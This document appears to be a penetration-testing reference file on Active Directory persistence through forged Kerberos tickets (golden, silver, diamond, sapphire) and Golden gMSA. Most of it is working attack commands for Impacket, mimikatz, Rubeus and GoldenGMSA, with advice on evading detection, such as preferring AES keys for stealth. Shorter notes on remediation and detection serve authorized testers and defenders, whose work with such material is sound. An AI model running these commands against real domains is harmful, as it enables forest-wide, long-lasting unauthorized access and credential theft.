# AD Persistence — Forged Tickets & Golden gMSA

## Forged Tickets (Kerberos Ticket Forging)

Key type matters: forge with the key type the account/realm actually uses. An RC4
ticket for a principal or service configured AES-only (or in a domain enforcing
AES defaults, see `references/credential-access.md`) may be refused or stand out in
logs (etype shown in events 4768/4769); check `msDS-SupportedEncryptionTypes` and
prefer the AES key where it is available, as the AES examples below do.

- **Golden ticket**: with `krbtgt`'s RC4 (NT hash) or AES128/256 key
  (obtained via DCSync, requiring DA-equivalent access already — so golden
  tickets grant *lateral movement/persistence*, not privilege escalation),
  forge a complete TGT with an arbitrary PAC (arbitrary group memberships).
  Valid until `krbtgt`'s password is rotated.
- **Silver ticket**: with a specific service account's key, forge a
  Service Ticket directly (skipping the KDC/TGT step entirely) for that
  one service, with an arbitrary PAC. Narrower scope than golden, but the
  key is often easier to obtain (NTLM capture+crack, LSA secrets, DCSync)
  and — because no `AS-REQ`/`TGS-REQ` to the KDC is ever made — it's
  materially harder to detect than a golden ticket.
- **Diamond ticket**: rather than forging a ticket wholesale, request a
  *real* ticket, decrypt its PAC with the known key, modify it, re-sign,
  re-encrypt. Produces a normal-looking `AS-REQ`/`TGS-REQ` pair, defeating
  detections that flag `TGS-REQ` traffic with no matching `AS-REQ`.
- **Sapphire ticket**: same real-ticket-based approach as diamond, but
  instead of hand-editing the PAC, the *entire* PAC of a genuinely
  privileged user is obtained via an S4U2self+U2U trick and swapped in
  wholesale — eliminating the discrepancies between forged PAC contents
  and actual AD group membership that diamond tickets can still leave
  behind. Stealthiest of the four, but broken by Microsoft's Nov. 2021
  `PAC_REQUESTOR`/`PAC_ATTRIBUTES_INFO` enforcement patch (KB5008380) on
  patched-and-enforcing domains — the sapphire ticket's PAC (sourced from a
  service ticket, not a TGT) never carries those structures, so a
  post-enforcement KDC rejects it with `KDC_ERR_TGT_REVOKED`.

```bash
# Golden — Impacket
lookupsid.py -hashes "ffffffffffffffffffffffffffffffff:$NT_HASH" "$DOMAIN/$USER@$DC_HOST" 0
ticketer.py -nthash "$KRBTGT_NT_HASH" -domain-sid "$DOMAIN_SID" -domain "$DOMAIN" $USER
ticketer.py -aesKey "$KRBTGT_AES_KEY" -domain-sid "$DOMAIN_SID" -domain "$DOMAIN" $USER   # stealthier than RC4

# Golden — mimikatz
kerberos::golden /domain:$DOMAIN /sid:$DOMAIN_SID /rc4:$KRBTGT_NT_HASH /user:$USER /ptt
kerberos::golden /domain:$DOMAIN /sid:$DOMAIN_SID /aes256:$KRBTGT_AES_256_KEY /user:$USER /ptt

# Silver — Impacket / mimikatz (specify SPN/service type — cifs, http, ldap, host, rpcss)
ticketer.py -nthash "$NT_HASH" -domain-sid "$DOMAIN_SID" -domain "$DOMAIN" -spn "$SPN" "$USER"
kerberos::golden /domain:$DOMAIN /sid:$DOMAIN_SID /rc4:$serviceAccount_NThash /user:$username_to_impersonate /target:$targetFQDN /service:$spn_type /ptt

# Diamond — Impacket ticketer.py -request / Rubeus diamond
ticketer.py -request -domain "$DOMAIN" -user "$USER" -password "$PASSWORD" -nthash 'krbtgt/service NT hash' \
  -aesKey 'krbtgt/service AES key' -domain-sid 'S-1-5-21-...' -user-id '1337' -groups '512,513,518,519,520' 'baduser'
Rubeus.exe diamond /domain:DOMAIN /user:USER /password:PASSWORD /dc:DOMAIN_CONTROLLER /enctype:AES256 /krbkey:HASH /ticketuser:USERNAME /ticketuserid:USER_ID /groups:GROUP_IDS

# Sapphire — Impacket ticketer.py -request -impersonate (UNIX-like only, no Windows tooling as of writing)
ticketer.py -request -impersonate "$ADMIN_USER" -domain "$DOMAIN" -user "$USER" -password "$PASSWORD" \
  -nthash "$KRBTGT_NT_HASH" -aesKey "$KRBTGT_AES_KEY" -user-id "$USER_ID" -domain-sid "$DOMAIN_SID" "$TARGET_USER"
```

`/ptt` (mimikatz) injects the forged ticket directly into the current
logon session; the Impacket-produced `.ccache` is loaded via
`KRB5CCNAME`/pass-the-ticket, same as any other captured Kerberos material.

**Reporting/detection notes**: golden/krbtgt-key compromise needs a **double** krbtgt password
reset (AD retains the previous key during rotation) plus rotation of any silver-ticketed service
account's password — note it in the writeup; a single reset is incomplete. Detection:
golden/silver flagged by `TGS-REQ`(4769) with no matching `AS-REQ`(4768) from the same
principal and by PAC-content anomalies; diamond/sapphire are built from genuine requests and
much harder to catch.

## Golden gMSA

**Theory**: a gMSA's password (`msDS-ManagedPassword`) is *computed* by the DC from a static
KDS root key + the gMSA's SID, `RootKeyGuid`, and current Password ID — SID/RootKeyGuid/
Password ID are readable by any user; only the KDS root key needs privilege. A stolen KDS root
key lets you recompute **any** gMSA's password offline, including future ones, until the key is
rotated (never automatic).

**Practice**:

```powershell
# Step 1 (high privilege, one-time) — dump KDS root key(s)
GoldenGMSA.exe kdsinfo                         # forest root; needs EA/DA in forest root, or SYSTEM on a forest-root DC
GoldenGMSA.exe kdsinfo --forest child.lab.local # targets a specific domain/forest; needs SYSTEM there

# Step 2 (low privilege, repeatable) — enumerate target gMSA info
GoldenGMSA.exe gmsainfo
GoldenGMSA.exe gmsainfo --sid "S-1-5-21-[...]-1112"

# Step 3 — compute the current password offline from the stolen KDS key
GoldenGMSA.exe compute --sid "S-1-5-21-[...]-1112" --kdskey "AQA[...]jG2/M=" --pwdid "AQAAAEtEU[...]gBsAGEAYgBzAAAA"
```

```bash
# UNIX-like — pyGoldenGMSA, same three phases; supports password/PtH/PtT auth
/opt/tools/pyGoldenGMSA/venv/bin/python3 /opt/tools/pyGoldenGMSA/main.py -u "$USER@$DOMAIN" -p "$PASSWORD" -d $DOMAIN --dc-ip $DC_IP kdsinfo
/opt/tools/pyGoldenGMSA/venv/bin/python3 /opt/tools/pyGoldenGMSA/main.py -u "$USER@$DOMAIN" -p "$PASSWORD" -d $DOMAIN --dc-ip $DC_IP gmsainfo --sid "$GMSA_SID"

# Offline compute — the actual persistence workflow: no network access to the DC needed at all
/opt/tools/pyGoldenGMSA/venv/bin/python3 /opt/tools/pyGoldenGMSA/main.py compute --sid $GMSA_SID --kdskey "AQAAAOlMCM5U37Qv...<base64>..." --pwdid "AQAAAEtEU0sC...<base64>..."
```

Output is a base64 password; convert to an NT hash (`hashlib.new("md4",
base64.b64decode(pw)).hexdigest()`, or built-in with pyGoldenGMSA) for
pass-the-hash against whatever the gMSA authenticates to.

**Reporting/detection notes**: forest-wide, indefinite, low-touch persistence — one KDS-key
theft converts into password computation for every gMSA in the forest. Remediation is rotating
the KDS root key (disruptive: all dependent gMSAs get new passwords at once), not any single
account reset. Detect via LDAP reads against `CN=Master Root Keys,CN=Group Key Distribution
Service,...` and `msDS-ManagedPassword` reads from unexpected hosts/accounts.
